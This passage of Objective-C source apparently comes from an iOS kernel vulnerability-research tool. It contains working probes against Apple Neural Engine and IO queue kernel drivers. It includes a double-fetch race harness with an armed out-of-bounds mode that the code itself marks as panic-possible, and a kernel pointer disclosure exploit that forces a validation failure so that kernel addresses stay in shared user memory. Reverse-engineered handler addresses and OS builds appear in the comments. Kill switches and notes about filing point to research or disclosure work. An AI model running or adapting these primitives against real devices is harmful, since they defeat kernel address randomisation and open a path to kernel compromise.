        p208_log([NSString stringWithFormat:@"[P0] sel42 in={%llu,%llu} kr=0x%x qid=0x%llx s1=0x%llx | sel45(count=0) kr=0x%x",
                  (unsigned long long)candIn[t][0], (unsigned long long)candIn[t][1], (unsigned)kr,
                  (unsigned long long)qid64, (unsigned long long)sOut[1], (unsigned)kr45]);
        if (kr == 0 && qid64 != 0) {
            if (nCreated < 16) { createdQids[nCreated] = (uint32_t)qid64; createdS1[nCreated] = sOut[1]; nCreated++; }
            if (kr45 == 0) { bestQid = qid64; bestKr45 = 0; break; }
            if (bestQid == 0 && kr45 == (int)0xe00002bc) { bestQid = qid64; bestKr45 = kr45; }
        }
    }

    /* If queue exists but guard not ready, try sel 44 attach on LIVE queue(s) with candidate second IDs (NO sel 43!). */
    if (bestQid != 0 && bestKr45 != 0) {
        for (int qi = 0; qi < nCreated && bestKr45 != 0; qi++) {
            uint64_t q64 = createdQids[qi];
            uint64_t cands[5] = { createdS1[qi], q64, 1, 2, 0 };
            for (int ci = 0; ci < 5 && bestKr45 != 0; ci++) {
                uint64_t s44[2] = { q64, cands[ci] };
                int kr44 = callM(conn, 44, s44, 2, NULL, 0, NULL, NULL, NULL, NULL);
                uint64_t sIn1[1] = { q64 };
                uint8_t buf8[8] = {0};
                int kr45 = callM(conn, 45, sIn1, 1, buf8, 8, NULL, NULL, NULL, NULL);
                p208_log([NSString stringWithFormat:@"[P0-attach] sel44(qid=0x%llx, second=0x%llx) kr44=0x%x -> sel45(count=0) kr45=0x%x",
                          (unsigned long long)q64, (unsigned long long)cands[ci], (unsigned)kr44, (unsigned)kr45]);
                if (kr45 != (int)0xe00002bc) {
                    bestQid = q64; bestKr45 = kr45;
                    break;   /* state changed (either 0 ready or another guard code) — stop attaching */
                }
            }
        }
    }

    /* Also probe sel 46 read-only-ish query (c0=1,c1=2) on bestQid to learn queue state fields */
    if (bestQid != 0) {
        uint64_t sInQ[1] = { bestQid };
        uint64_t o46[4] = {0,0,0,0}; uint32_t o46c = 2;
        int kr46 = callM(conn, 46, sInQ, 1, NULL, 0, o46, &o46c, NULL, NULL);
        p208_log([NSString stringWithFormat:@"[P0-info] sel46(qid=0x%llx) kr=0x%x out=[0x%llx,0x%llx] outCnt=%u",
                  (unsigned long long)bestQid, (unsigned)kr46, (unsigned long long)o46[0], (unsigned long long)o46[1], (unsigned)o46c]);
    }

    if (bestQid == 0) {
        p208_log(@"[P0] No live IO queue found — clean stop.");
    } else if (bestKr45 != 0) {
        p208_log([NSString stringWithFormat:@"[P0] Best queue qid=0x%llx reached kr45=0x%x (not 0 — loop guard still unready or other code). Stopping safely before races.", (unsigned long long)bestQid, (unsigned)bestKr45]);
    } else if (!arm) {
        p208_log([NSString stringWithFormat:@"[P0] READY: qid=0x%llx sel45(count=0) kr=0! Unarmed stop (create p208_arm.txt + force-quit to run P1 timing oracle).", (unsigned long long)bestQid]);
    } else if (s_p208_ran) {
        p208_log(@"ALREADY RAN P1 THIS PROCESS — force-quit to re-run.");
    } else {
        s_p208_ran = YES;
        uint64_t qid64 = bestQid;
        const size_t N = 1024;
        const size_t L = 8 + N * 24;
        uint8_t *pbuf = NULL;
        if (posix_memalign((void **)&pbuf, 4096, 32768) == 0 && pbuf) {
            memset(pbuf, 0, 32768);
            for (size_t i = 0; i < N; i++) *(uint32_t *)(pbuf + 8 + i * 24) = 0xFFFFFFFFu;
            uint8_t *small8 = (uint8_t *)calloc(1, 8 + 8 * 24);
            for (size_t i = 0; i < 8; i++) *(uint32_t *)(small8 + 8 + i * 24) = 0xFFFFFFFFu;
            uint64_t sInQ[1] = { qid64 };

            uint64_t t8sum = 0; int t8n = 0, t8err = 0;
            for (int i = 0; i < 80; i++) {
                uint64_t t0 = p208_ns_now();
                int kr = callM(conn, 45, sInQ, 1, small8, 8 + 8 * 24, NULL, NULL, NULL, NULL);
                uint64_t dt = p208_ns_now() - t0;
                if (kr == 0) { t8sum += dt; t8n++; } else t8err++;
            }
            uint64_t t1024sum = 0; int t1024n = 0, t1024err = 0;
            for (int i = 0; i < 80; i++) {
                *(volatile uint32_t *)pbuf = (uint32_t)N;
                uint64_t t0 = p208_ns_now();
                int kr = callM(conn, 45, sInQ, 1, pbuf, L, NULL, NULL, NULL, NULL);
                uint64_t dt = p208_ns_now() - t0;
                if (kr == 0) { t1024sum += dt; t1024n++; } else t1024err++;
            }
            uint64_t t8 = t8n ? t8sum / t8n : 0;
            uint64_t t1024 = t1024n ? t1024sum / t1024n : 0;
            p208_log([NSString stringWithFormat:@"[P1] baselines: 8-iter avg=%lluns (ok=%d err=%d) | 1024-iter avg=%lluns (ok=%d err=%d)", t8, t8n, t8err, t1024, t1024n, t1024err]);

            if (t8n == 0 || t1024n == 0) {
                p208_log(@"[P1] baseline calls failed — clean stop before race.");
            } else {
                uint64_t threshold = (t1024 > t8) ? (t8 + (t1024 - t8) * 35 / 100) : (t1024 / 2);
                p208_log([NSString stringWithFormat:@"[P1] starting count flip 1024<->8 (NEVER >1024 — zero OOB). fast threshold=%lluns", threshold]);

                g_p208_flip_mode = 0;
                g_p208_flip_stop = 0;
                g_p208_flip_ptr = (volatile uint32_t *)pbuf;
                pthread_t ft;
                int thOk = (pthread_create(&ft, NULL, p208_flip_thread, NULL) == 0);
                uint64_t ok = 0, fast = 0, badarg = 0, otherErr = 0, minDur = ~0ULL, sumDur = 0, firstErr = 0;
                uint64_t start = p208_ns_now();
                int iters = 0;
                while ((p208_ns_now() - start) < 2500000000ULL && iters < 6000) {
                    *(volatile uint32_t *)pbuf = (uint32_t)N;
                    uint64_t t0 = p208_ns_now();
                    int kr = callM(conn, 45, sInQ, 1, pbuf, L, NULL, NULL, NULL, NULL);
                    uint64_t dt = p208_ns_now() - t0;
                    iters++;
                    if (kr == 0) {
                        ok++; sumDur += dt;
                        if (dt < minDur) minDur = dt;
                        if (dt <= threshold) fast++;
                    } else if (kr == (int)0xe00002c2) badarg++;
                    else { otherErr++; if (!firstErr) firstErr = (uint64_t)(uint32_t)kr; }
                }
                if (thOk) { g_p208_flip_stop = 1; pthread_join(ft, NULL); }
                *(volatile uint32_t *)pbuf = (uint32_t)N;
                uint64_t avg = ok ? (sumDur / ok) : 0;
                p208_log([NSString stringWithFormat:@"[P1] race results: iters=%d kr=0 ok=%llu (avg=%lluns min=%lluns) | fast=%llu (%.1f%%) | 2c2=%llu otherErr=%llu(first=0x%llx)",
                          iters, (unsigned long long)ok, (unsigned long long)avg, (unsigned long long)(minDur == ~0ULL ? 0 : minDur),
                          (unsigned long long)fast, ok ? (double)fast * 100.0 / (double)ok : 0.0,
                          (unsigned long long)badarg, (unsigned long long)otherErr, (unsigned long long)firstErr]);
                BOOL sharedEvidence = (t1024 >= 2 * t8 || t8 == 0) ? (ok >= 20 && fast * 5 >= ok) : (ok >= 20 && fast * 2 >= ok && badarg > 0);
                p208_log([NSString stringWithFormat:@"[P1] VERDICT: user-shared count double-fetch evidence = %@ (NOT hasKread).",
                          sharedEvidence ? @"LIKELY YES (early exit on user-flipped count)" : @"NOT SEEN in timing"]);

                if (oobArm) {
                    p208_log(@"[P2] OOB ARM PRESENT: flip count 1024<->0x40000 — PANIC-POSSIBLE. Expected unslid fault PC: 0xfffffe000a0ba82c.");
                    g_p208_flip_mode = 1;
                    g_p208_flip_stop = 0;
                    int pok = (pthread_create(&ft, NULL, p208_flip_thread, NULL) == 0);
                    uint64_t st2 = p208_ns_now();
                    int it2 = 0, ok2 = 0;
                    while ((p208_ns_now() - st2) < 2000000000ULL && it2 < 3000) {
                        *(volatile uint32_t *)pbuf = (uint32_t)N;
                        int kr = callM(conn, 45, sInQ, 1, pbuf, L, NULL, NULL, NULL, NULL);
                        if (kr == 0) ok2++;
                        it2++;
                    }
                    if (pok) { g_p208_flip_stop = 1; pthread_join(ft, NULL); }
                    *(volatile uint32_t *)pbuf = (uint32_t)N;
                    p208_log([NSString stringWithFormat:@"[P2] SURVIVED OOB flip window without kernel panic (iters=%d kr0=%d).", it2, ok2]);
                }
            }
            free(small8);
            free(pbuf);
        }
    }

    /* Intentionally do NOT call sel43 (destroy). Close user client cleanly — kernel releases owned queues via clientClose. */
    if (cClose && conn) cClose(conn);
    p208_log(@"=== p208 done (conn closed cleanly via IOServiceClose, no sel43). hasKread=NO. ===");
    if (lfd >= 0) { close(lfd); g_p208_lfd = -1; }
    return [NSString stringWithContentsOfFile:lp encoding:NSUTF8StringEncoding error:nil] ?: @"p208 ran";
}


/* ============================================================================
 * p209 — H16 ANE ProgramCreateInstance (table 0x8080980 sel 9, handler 0xfffffe0008d163f8)
 * shared-struct kernel VA disclosure discriminator on 27.3 24C65 (unpatched 27.3.1 24C101 & 27.4b1:
 * H16 ANE logic-identical across 24C65..27.4b1 per note 305).
 *
 * Static chain (AppleH16ANEInterface 24C65, Ghidra-verified):
 *  - Table 0x8080980 row 9 (sin=0x20, sout=0): wrapper 0xfffffe0008d1c178 checks in[1]==0x1ac918 and
 *    in[3]==0xe8 then tail-calls 0xfffffe0008d163f8(ClientDevice=[UC+0x10], in).
 *  - createInstB maps in[0] (params, 0x1ac918B, flags 0x20003 COW) and in[2] (lVar2, 0xe8B, flags=3 NO COW)
 *    via withAddressRange (0xfffffe000b3e75cc) and maps lVar2 with map(0) (shared user physical pages).
 *  - It reads dataPtr=lVar2[0xd8] and size=lVar2[0xe0], maps dataPtr (flags=3, map(0)) to kernel VA uVar5,
 *    and stores uVar5 and derived kernel VAs with plain stp into lVar2+0x18..+0x98 and lVar2+0xd8.
 *  - Calls 0x8d16b1c -> 0x8c62c90; zeroing of lVar2 fields ONLY happens if return == 0.
 *    Inside 0x8c62c90: ldr w8,[x25,#0x108] (numProcs): numProcs==0 fails validation -> uVar16=0xe00002c2
 *    non-zero -> 0x8c62c90 returns non-zero -> createInstB SKIPS WIPE -> kernel VAs stay in user memory.
 *  - Probe never creates a program or touches ANE firmware (fails before client lookup/program lookup).
 * ========================================================================== */
typedef int (*fn_p209_CallMethod)(uint32_t conn, uint32_t sel, const uint64_t *in, uint32_t inCnt,
                                  const void *inStruct, size_t inStructSz, uint64_t *out, uint32_t *outCnt,
                                  void *outStruct, size_t *outStructSz);

static int g_p209_lfd = -1;
static void p209_log(NSString *s) {
    if (!s) return;
    const char *c = s.UTF8String;
    if (g_p209_lfd >= 0 && c) {
        write(g_p209_lfd, c, strlen(c)); write(g_p209_lfd, "\n", 1);
        fsync(g_p209_lfd); fcntl(g_p209_lfd, F_FULLFSYNC);
    }
}

static volatile int g_p209_spin_stop = 0;
static volatile uint64_t g_p209_spin_seen[32];
static volatile uint32_t g_p209_spin_n = 0;
static volatile uint64_t *g_p209_spin_ptr = NULL;

static void *p209_spin_thread(void *arg) {
    (void)arg;
    volatile uint64_t *p = g_p209_spin_ptr;
    if (!p) return NULL;
    while (!g_p209_spin_stop) {
        uint64_t a = p[3];   /* +0x18 */
        uint64_t b = p[0x1b]; /* +0xd8 */
        uint64_t c = p[0x13]; /* +0x98 */
        if (((a & 0xffff000000000000ULL) == 0xffff000000000000ULL || (b & 0xffff000000000000ULL) == 0xffff000000000000ULL || (c & 0xffff000000000000ULL) == 0xffff000000000000ULL)) {
            uint32_t idx = __sync_fetch_and_add(&g_p209_spin_n, 1);
            if (idx < 32) {
                g_p209_spin_seen[idx] = a;
                if ((b & 0xffff000000000000ULL) == 0xffff000000000000ULL) g_p209_spin_seen[idx] = b;
                if ((c & 0xffff000000000000ULL) == 0xffff000000000000ULL) g_p209_spin_seen[idx] = c;
            }
        }
    }
    return NULL;
}

+ (NSString *)tapAneInstLeak {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"/tmp";
    NSString *lp = [docs stringByAppendingPathComponent:@"p209_ane_leak_log.txt"];
    int lfd = open(lp.fileSystemRepresentation, O_CREAT | O_TRUNC | O_WRONLY, 0644);
    g_p209_lfd = lfd;
    { int dfd = open(docs.fileSystemRepresentation, O_RDONLY); if (dfd >= 0) { fsync(dfd); close(dfd); } }

    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL killSw = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p209_noarm.txt"]];
    p209_log([NSString stringWithFormat:@"=== p209 session %@ BUILD p209-ane-instptr-leak-v1 ===", LabLocalMilitaryNow() ?: @"?"]);
    p209_log([NSString stringWithFormat:@"machine %@ os %@ killSw=%d hasKread=NO (non-destructive kernel pointer disclosure probe; fails numProcs check before program creation)", [LabDeviceProfile machine] ?: @"?", [LabDeviceProfile osversion] ?: @"?", (int)killSw]);
    if (killSw) { p209_log(@"STOP kill switch p209_noarm.txt"); if (lfd >= 0) close(lfd); g_p209_lfd = -1; return @"p209 kill switch active"; }

    void *hk = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW);
    if (!hk) { p209_log(@"STOP dlopen IOKit failed"); if (lfd >= 0) close(lfd); g_p209_lfd = -1; return @"p209: no IOKit"; }
    fn_IOServiceOpen cOpen = (fn_IOServiceOpen)dlsym(hk, "IOServiceOpen");
    fn_IOServiceClose cClose = (fn_IOServiceClose)dlsym(hk, "IOServiceClose");
    fn_IOObjectRelease oRel = (fn_IOObjectRelease)dlsym(hk, "IOObjectRelease");
    fn_IOServiceMatching mMatch = (fn_IOServiceMatching)dlsym(hk, "IOServiceMatching");
    fn_IOServiceGetMatchingService getSvc = (fn_IOServiceGetMatchingService)dlsym(hk, "IOServiceGetMatchingService");
    fn_p209_CallMethod callM = (fn_p209_CallMethod)dlsym(hk, "IOConnectCallMethod");
    if (!cOpen || !cClose || !mMatch || !getSvc || !callM) { p209_log(@"STOP dlsym failed"); if (lfd >= 0) close(lfd); g_p209_lfd = -1; return @"p209: dlsym failed"; }

    uint32_t svc = getSvc(0, mMatch("H1xANELoadBalancer"));
    p209_log([NSString stringWithFormat:@"[svc] H1xANELoadBalancer service=0x%x", (unsigned)svc]);
    if (!svc) { if (lfd >= 0) close(lfd); g_p209_lfd = -1; return @"p209: H1xANELoadBalancer not found"; }

    /* Also note H11ANEIn open codes for reference (log-only). */
    uint32_t svcIn = getSvc(0, mMatch("H11ANEIn"));
    if (svcIn) {
        for (uint32_t t = 0; t < 2; t++) {
            uint32_t tc = 0; int kr = cOpen(svcIn, mach_task_self(), t, &tc);
            p209_log([NSString stringWithFormat:@"[ref-open] H11ANEIn type=%u kr=0x%x", (unsigned)t, (unsigned)kr]);
            if (kr == 0 && tc) cClose(tc);
        }
        if (oRel) oRel(svcIn);
    }

    int leaksFound = 0;
    const uint32_t tryTypes[2] = {1, 4};
    for (int ti = 0; ti < 2; ti++) {
        uint32_t type = tryTypes[ti];
        uint32_t conn = 0;
        int krO = cOpen(svc, mach_task_self(), type, &conn);
        p209_log([NSString stringWithFormat:@"[open] H1xANELoadBalancer type=%u kr=0x%x conn=0x%x", (unsigned)type, (unsigned)krO, (unsigned)conn]);
        if (krO != 0 || !conn) continue;

        /* sel 0 Device Open (0x88 -> 0x88 zeroed, proven kr=0 on type 1 by p109). */
        uint8_t in88[0x88]; memset(in88, 0, sizeof in88);
        uint8_t out88[0x88]; memset(out88, 0, sizeof out88);
        size_t out88sz = sizeof out88;
        uint64_t inS0[4] = {0,0,0,0}; uint32_t outSC = 0;
        int kr0 = callM(conn, 0, inS0, 0, in88, sizeof in88, NULL, &outSC, out88, &out88sz);
        p209_log([NSString stringWithFormat:@"[t%u] sel0 DeviceOpen kr=0x%x out88sz=%zu", (unsigned)type, (unsigned)kr0, out88sz]);

        /* Control: sel 7 GetStatus (table 0x8080980 row7: sin=0 sout=0x80). */
        uint8_t stOut[0x80]; memset(stOut, 0, sizeof stOut); size_t stSz = sizeof stOut;
        int kr7 = callM(conn, 7, NULL, 0, NULL, 0, NULL, NULL, stOut, &stSz);
        int nzSt = 0; for (int i = 0; i < 0x80; i++) if (stOut[i]) nzSt++;
        p209_log([NSString stringWithFormat:@"[t%u] ctrl sel7 GetStatus kr=0x%x stSz=%zu nonzeroBytes=%d", (unsigned)type, (unsigned)kr7, stSz, nzSt]);

        /* Leak test buffers: page-aligned via mmap. */
        size_t paramsSz = 0x200000;
        uint8_t *params = mmap(NULL, paramsSz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
        uint8_t *shOut = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
        uint8_t *dataBuf = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
        if (params == MAP_FAILED || shOut == MAP_FAILED || dataBuf == MAP_FAILED) {
            p209_log(@"[mmap] FAILED — skipping leak test on this type");
            cClose(conn); continue;
        }
        memset(params, 0, paramsSz);
        memset(shOut, 0xAA, 0x4000);
        memset(dataBuf, 0x11, 0x4000);
        memcpy(params + 8, "p209leaktest", 12);
        *(uint32_t *)(params + 0x108) = 0;   /* numProcs = 0 -> non-zero error in 0x8c62c90 before any lookup */

        *(uint32_t *)(shOut + 0x48) = 0;    /* uVar7 countA = 0 */
        *(uint32_t *)(shOut + 0x90) = 0;    /* uVar6 countB = 0 */
        *(uint32_t *)(shOut + 0x94) = 0;    /* count94 = 0 -> required size 0 <= 0x4000 */
        *(uint64_t *)(shOut + 0xd8) = (uint64_t)(uintptr_t)dataBuf;
        *(uint64_t *)(shOut + 0xe0) = 0x4000;

        uint64_t in32[4] = { (uint64_t)(uintptr_t)params, 0x1ac918ULL, (uint64_t)(uintptr_t)shOut, 0xe8ULL };

        g_p209_spin_stop = 0; g_p209_spin_n = 0;
        for (int i = 0; i < 32; i++) g_p209_spin_seen[i] = 0;
        g_p209_spin_ptr = (volatile uint64_t *)shOut;
        pthread_t th; int thOk = (pthread_create(&th, NULL, p209_spin_thread, NULL) == 0);

        int kr9 = callM(conn, 9, NULL, 0, in32, 0x20, NULL, NULL, NULL, NULL);

        if (thOk) { g_p209_spin_stop = 1; pthread_join(th, NULL); }
        g_p209_spin_ptr = NULL;

        p209_log([NSString stringWithFormat:@"[t%u] sel9 leak call kr=0x%x spinCaptured=%u", (unsigned)type, (unsigned)kr9, (unsigned)g_p209_spin_n]);
        uint32_t kpPost = 0, kpSpin = 0;
        NSMutableString *line = [NSMutableString stringWithString:[NSString stringWithFormat:@"[t%u] post-call non-0xAA qwords in shOut[0..0xe8):", (unsigned)type]];
        for (int off = 0; off < 0xe8; off += 8) {
            uint64_t v = *(uint64_t *)(shOut + off);
            if (v != 0xaaaaaaaaaaaaaaaaULL) {
                [line appendFormat:@" +0x%x=0x%llx", off, (unsigned long long)v];
                if ((v & 0xffff000000000000ULL) == 0xffff000000000000ULL) kpPost++;
            }
        }
        p209_log(line);
        uint32_t lim = g_p209_spin_n < 32 ? g_p209_spin_n : 32;
        for (uint32_t i = 0; i < lim; i++) if ((g_p209_spin_seen[i] & 0xffff000000000000ULL) == 0xffff000000000000ULL) kpSpin++;
        p209_log([NSString stringWithFormat:@"[t%u] kernel-band ptrs: postCall=%u spinWindow=%u", (unsigned)type, kpPost, kpSpin]);
        if (kpPost > 0 || kpSpin > 0) {
            leaksFound++;
            p209_log([NSString stringWithFormat:@"[t%u] *** KERNEL POINTER CANDIDATE LEAK DETECTED (leak-only, not kread; classify VA range before filing) ***", (unsigned)type]);
        }

        munmap(params, paramsSz); munmap(shOut, 0x4000); munmap(dataBuf, 0x4000);
        /* Intentionally do NOT call DeviceClose sel1; close user client connection cleanly via IOServiceClose. */
        cClose(conn);
    }

    if (oRel) oRel(svc);
    p209_log([NSString stringWithFormat:@"=== p209 done leaksOnTypes=%d hasKread=NO. Log Documents/p209_ane_leak_log.txt ===", leaksFound]);
    if (lfd >= 0) { close(lfd); g_p209_lfd = -1; }
    return [NSString stringWithContentsOfFile:lp encoding:NSUTF8StringEncoding error:nil] ?: @"p209 ran";
}

+ (NSString *)tapAneInstancePath {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"/tmp";
    NSString *lp = [docs stringByAppendingPathComponent:@"p210_ane_inst_log.txt"];
    int lfd = open(lp.fileSystemRepresentation, O_CREAT | O_TRUNC | O_WRONLY, 0644);
    g_p210_lfd = lfd;
    { int dfd = open(docs.fileSystemRepresentation, O_RDONLY); if (dfd >= 0) { fsync(dfd); close(dfd); } }

    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL killSw = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p210_noarm.txt"]];
    p210_log([NSString stringWithFormat:@"=== p210 session %@ BUILD p210-ane-newinst-and-open-census-v2-nsurl-fix ===", LabLocalMilitaryNow() ?: @"?"]);
    p210_log([NSString stringWithFormat:@"machine %@ os %@ killSw=%d hasKread=NO (non-destructive _ANEClient NewInstance + IOServiceOpen type census)", [LabDeviceProfile machine] ?: @"?", [LabDeviceProfile osversion] ?: @"?", (int)killSw]);
    if (killSw) { if (lfd >= 0) close(lfd); g_p210_lfd = -1; return @"p210 kill switch"; }

    void *hk = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW);
    fn_IOServiceOpen cOpen = (fn_IOServiceOpen)dlsym(hk, "IOServiceOpen");
    fn_IOServiceClose cClose = (fn_IOServiceClose)dlsym(hk, "IOServiceClose");
    fn_IOObjectRelease oRel = (fn_IOObjectRelease)dlsym(hk, "IOObjectRelease");
    fn_IOServiceMatching mMatch = (fn_IOServiceMatching)dlsym(hk, "IOServiceMatching");
    fn_IOServiceGetMatchingService getSvc = (fn_IOServiceGetMatchingService)dlsym(hk, "IOServiceGetMatchingService");
    if (hk && cOpen && cClose && mMatch && getSvc) {
        const char *svcs[2] = { "H1xANELoadBalancer", "H11ANEIn" };
        for (int s = 0; s < 2; s++) {
            uint32_t svc = getSvc(0, mMatch(svcs[s]));
            if (!svc) { p210_log([NSString stringWithFormat:@"[census] %s not found", svcs[s]]); continue; }
            for (uint32_t t = 0; t <= 16; t++) {
                uint32_t conn = 0;
                int kr = cOpen(svc, mach_task_self(), t, &conn);
                p210_log([NSString stringWithFormat:@"[census] %s IOServiceOpen type=%u kr=0x%x", svcs[s], (unsigned)t, (unsigned)kr]);
                if (kr == 0 && conn) cClose(conn);
            }
            if (oRel) oRel(svc);
        }
    }

    /* Stage B: _ANEClient userland NewInstance path */
    void *h = dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine", RTLD_NOW);
    Class ClientCls = NSClassFromString(@"_ANEClient");
    Class ModelCls = NSClassFromString(@"_ANEModel");
    p210_log([NSString stringWithFormat:@"[B0] dlopen AppleNeuralEngine=%p ClientCls=%p ModelCls=%p", h, ClientCls, ModelCls]);
    if (!ClientCls || !ModelCls) { if (lfd >= 0) close(lfd); g_p210_lfd = -1; return @"p210: ANE classes missing"; }

    /* List NewInstance / Instance methods on _ANEClient and _ANEModel for exact inventory. */
    for (Class cls in @[ (Class)ClientCls, (Class)ModelCls ]) {
        unsigned int mc = 0;
        Method *ms = class_copyMethodList(cls, &mc);
        NSMutableArray<NSString *> *hits = [NSMutableArray array];
        for (unsigned int i = 0; i < mc; i++) {
            NSString *nm = NSStringFromSelector(method_getName(ms[i]));
            if ([nm containsString:@"NewInstance"] || [nm containsString:@"Instance"]) [hits addObject:nm];
        }
        if (ms) free(ms);
        p210_log([NSString stringWithFormat:@"[B0] %s Instance methods (%lu): %@", class_getName(cls), (unsigned long)hits.count, [hits componentsJoinedByString:@", "]]);
    }

    NSString *murl = [[NSBundle mainBundle] pathForResource:@"simple_1in1out" ofType:@"mlmodelc"];
    p210_log([NSString stringWithFormat:@"[B1] model bundle path=%@", murl ?: @"nil"]);
    id client = nil;
    if ([ClientCls respondsToSelector:NSSelectorFromString(@"sharedConnection")]) {
        client = ((id (*)(id, SEL))objc_msgSend)(ClientCls, NSSelectorFromString(@"sharedConnection"));
    }
    p210_log([NSString stringWithFormat:@"[B1] sharedConnection=%@", client ? NSStringFromClass([client class]) : @"nil"]);

    SEL mkSel = NSSelectorFromString(@"modelAtURLWithSourceURL:sourceURL:key:cacheURLIdentifier:");
    id loadedModel = nil;
    NSDictionary *baseOpts = @{};
    unsigned int q = 2;

    if (client && murl && [ModelCls respondsToSelector:mkSel]) {
        NSString *uk = [NSString stringWithFormat:@"p210-%u-%u", (unsigned)getpid(), (unsigned)time(NULL)];
        NSURL *murlObj = [NSURL fileURLWithPath:murl isDirectory:NO];
        @try { loadedModel = ((id (*)(id, SEL, id, id, id, id))objc_msgSend)(ModelCls, mkSel, murlObj, murlObj, uk, uk); }
        @catch (NSException *ex) { p210_log([NSString stringWithFormat:@"[B1] modelAtURL exception %@: %@", ex.name ?: @"?", ex.reason ?: @"?"]); loadedModel = nil; }
        if (loadedModel) {
            NSError *lErr = nil;
            SEL ls = NSSelectorFromString(@"loadModel:options:qos:error:");
            BOOL ok = NO;
            if ([client respondsToSelector:ls]) {
                @try { ok = ((BOOL (*)(id, SEL, id, id, unsigned int, NSError **))objc_msgSend)(client, ls, loadedModel, baseOpts, q, &lErr); }
                @catch (NSException *ex) { p210_log([NSString stringWithFormat:@"[B1] loadModel EXCEPTION %@", ex.reason ?: @"?"]); }
            }
            uint64_t h = p210_prog_handle(loadedModel);
            p210_log([NSString stringWithFormat:@"[B1] loadModel ok=%d programHandle=0x%llx", (int)ok, (unsigned long long)h]);
            p210_describe_err(@"[B1-load]", lErr);

            /* NewInstance calls on same loaded model object (arg count checked inside helper). */
            const char *niSels[2] = { "loadModelNewInstance:options:modelInstParams:qos:error:", "doLoadModelNewInstance:options:modelInstParams:qos:error:" };
            for (int i = 0; i < 2; i++) {
                SEL ns = NSSelectorFromString([NSString stringWithUTF8String:niSels[i]]);
                p210_call_newinst(client, ns, loadedModel, baseOpts, @{}, q, [NSString stringWithFormat:@"[B2 emptyMip %s]", niSels[i]]);
                NSDictionary *mip2 = h ? @{@"programHandle": @(h)} : @{@"handle": @1};
                p210_call_newinst(client, ns, loadedModel, baseOpts, mip2, q, [NSString stringWithFormat:@"[B3 handleMip %s]", niSels[i]]);
            }

            /* Clean unload */
            for (NSString *usName in @[@"unloadModel:options:qos:error:", @"doUnloadModel:options:qos:error:"]) {
                SEL us = NSSelectorFromString(usName);
                if ([client respondsToSelector:us]) {
                    NSError *uErr = nil;
                    @try {
                        BOOL uok = ((BOOL (*)(id, SEL, id, id, unsigned int, NSError **))objc_msgSend)(client, us, loadedModel, baseOpts, q, &uErr);
                        p210_log([NSString stringWithFormat:@"[cleanup] %@ -> ok=%d", usName, (int)uok]);
                        break;
                    } @catch (NSException *ex) { p210_log([NSString stringWithFormat:@"[cleanup] %@ ex %@", usName, ex.reason ?: @"?"]); }
                }
            }
        }
    }

    p210_log(@"=== p210 done. hasKread=NO. Log Documents/p210_ane_inst_log.txt ===");
    if (lfd >= 0) { close(lfd); g_p210_lfd = -1; }
    return [NSString stringWithContentsOfFile:lp encoding:NSUTF8StringEncoding error:nil] ?: @"p210 ran";
}

@end
